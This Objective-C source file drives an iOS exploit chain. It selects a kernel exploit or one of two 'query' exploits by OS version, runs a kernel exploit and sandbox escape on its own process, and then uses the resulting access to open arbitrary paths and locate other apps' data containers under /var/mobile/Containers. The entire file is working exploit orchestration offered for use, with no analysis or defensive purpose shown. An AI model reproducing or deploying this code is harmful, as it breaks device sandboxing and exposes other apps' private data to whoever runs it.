#import "XAccess.h"
extern "C" {
#import "access/bad_query.h"
#import "access/worse_query.h"
#import "access/mcm_bridge.h"
#import "access/kexploit_opa334.h"
#import "access/sandbox_escape.h"
#import "access/kutils.h"
}
#import <UIKit/UIKit.h>

// Cadeia kernel REAL do 3106 (runKernelChain em KernelExploit.swift):
//   kexploit_opa334() → proc_self() → sandbox_escape() → probe.
// Deve ser chamada em thread de fundo (10–30s; o device pode travar brevemente).
int xaccess_kernel_setup(void) {
    if (sandbox_access_is_active() == 1) {
        return 0; // já ativo (kernel R/W persiste; sem sandbox probe)
    }
    NSLog(@"xaccess: STAGE 1/2 kexploit_opa334");
    int ret = kexploit_opa334();
    if (ret != 0) {
        NSLog(@"xaccess: kexploit_opa334 falhou (%d) — build/Soc não suportado ou corrida perdida", ret);
        return -1;
    }
    NSLog(@"xaccess: STAGE 2/2 sandbox_escape");
    uint64_t selfProc = proc_self();
    if (selfProc == 0) {
        NSLog(@"xaccess: proc_self() == 0");
        return -2;
    }
    int sbx = sandbox_escape(selfProc);
    if (sbx == 0 && sandbox_access_is_active() == 1) {
        NSLog(@"xaccess: sandbox escapada (R+W total)");
        return 0;
    }
    // iOS 17/18 (backend kernel): kernel R/W sozinho ainda é estado ativo
    // (mesmo comportamento do 3106); falhas viram erros claros no app.
    NSLog(@"xaccess: sandbox_escape retornou %d — continuando com kernel R/W (iOS < 26)", sbx);
    return 0;
}

@implementation XAccess

+ (XAccessBackend)backend {
    // Matriz EXATA do 3106 (ExploitSupportPolicy):
    //   kernel    : iOS 17.0–17.7.x · 18.0–18.7.1
    //   bad_query : iOS 26.0–26.6.1
    //   worse_query: iOS 26.7.0–26.7.2 · 27.0–27.2.1 · 27.3.x (experimental)
    NSOperatingSystemVersion v = [NSProcessInfo processInfo].operatingSystemVersion;
    NSInteger maj = v.majorVersion, min = v.minorVersion, pat = v.patchVersion;
    if (maj == 17) {
        return XAccessBackendKernel;
    }
    if (maj == 18 && (min < 7 || (min == 7 && pat <= 1))) {
        return XAccessBackendKernel;
    }
    if (maj == 26 && (min < 6 || (min == 6 && pat <= 1))) {
        return XAccessBackendBadQuery;
    }
    if (maj == 26 && min == 7 && pat <= 2) {
        return XAccessBackendWorseQuery;
    }
    if (maj == 27 && min <= 3) { // 27.3.x = experimental (ainda worse_query)
        return XAccessBackendWorseQuery;
    }
    return XAccessBackendUnsupported;
}

+ (NSString *)backendName {
    switch ([self backend]) {
        case XAccessBackendKernel:     return @"kernel";
        case XAccessBackendBadQuery:   return @"bad_query";
        case XAccessBackendWorseQuery: return @"worse_query";
        case XAccessBackendUnsupported:return @"unsupported";
    }
}

+ (BOOL)isIOSCompatible {
    return [self backend] != XAccessBackendUnsupported;
}

+ (BOOL)missingRequiredAppGroup {
    if ([self backend] != XAccessBackendWorseQuery) {
        return NO;
    }
    return !worse_query_available();
}

+ (void)prepare {
    if ([self backend] == XAccessBackendWorseQuery) {
        worse_query_recover();
    }
}

+ (BOOL)activateAccess {
    switch ([self backend]) {
        case XAccessBackendKernel:
            return xaccess_kernel_setup() == 0;
        case XAccessBackendBadQuery:
        case XAccessBackendWorseQuery:
            return YES; // ativação sob demanda no grant
        case XAccessBackendUnsupported:
            return NO;
    }
}

+ (int64_t)grantPath:(NSString *)path {
    if (!path.length) {
        return -1;
    }
    const char *cPath = [path UTF8String];
    switch ([self backend]) {
        case XAccessBackendKernel:
            // Kernel path: após o sandbox escape, o acesso é direto.
            return (xaccess_kernel_setup() == 0) ? 1 : -1;
        case XAccessBackendBadQuery:
            return bad_query((char *)cPath, false, NULL, false);
        case XAccessBackendWorseQuery:
            return worse_query_grant(cPath);
        case XAccessBackendUnsupported:
            return -1;
    }
}

+ (void)releaseHandle:(int64_t)handle {
    if (handle < 0) {
        return;
    }
    switch ([self backend]) {
        case XAccessBackendKernel:
            break;
        case XAccessBackendBadQuery:
            bad_query_release(handle);
            break;
        case XAccessBackendWorseQuery:
            worse_query_release(handle);
            break;
        case XAccessBackendUnsupported:
            break;
    }
}

+ (NSString *)containerPathForBundleId:(NSString *)bundleId {
    if (!bundleId.length) {
        return nil;
    }
    if (MCMBridgeAvailable()) {
        NSString *error = nil;
        NSString *path = MCMContainerPathForIdentifier(4 /* kMCMAppDataContainer */,
                                                       bundleId, NO, &error);
        if (path.length) {
            return path;
        }
    }
    // Fallback: varredura dos metadados MCM (funciona com grant de /var/mobile/Containers).
    NSString *root = @"/var/mobile/Containers/Data/Application";
    int64_t handle = [self grantPath:root];
    if (handle >= 0) {
        NSFileManager *fm = [NSFileManager defaultManager];
        for (NSString *entry in [fm contentsOfDirectoryAtPath:root error:nil] ?: @[]) {
            NSString *meta = [root stringByAppendingPathComponent:
                              [entry stringByAppendingPathComponent:
                               @".com.apple.mobile_container_manager.metadata.plist"]];
            NSDictionary *plist = [NSDictionary dictionaryWithContentsOfFile:meta];
            if ([plist[@"MCMMetadataIdentifier"] isEqualToString:bundleId]) {
                NSString *found = [root stringByAppendingPathComponent:entry];
                [self releaseHandle:handle];
                return found;
            }
        }
        [self releaseHandle:handle];
    }
    return nil;
}

@end
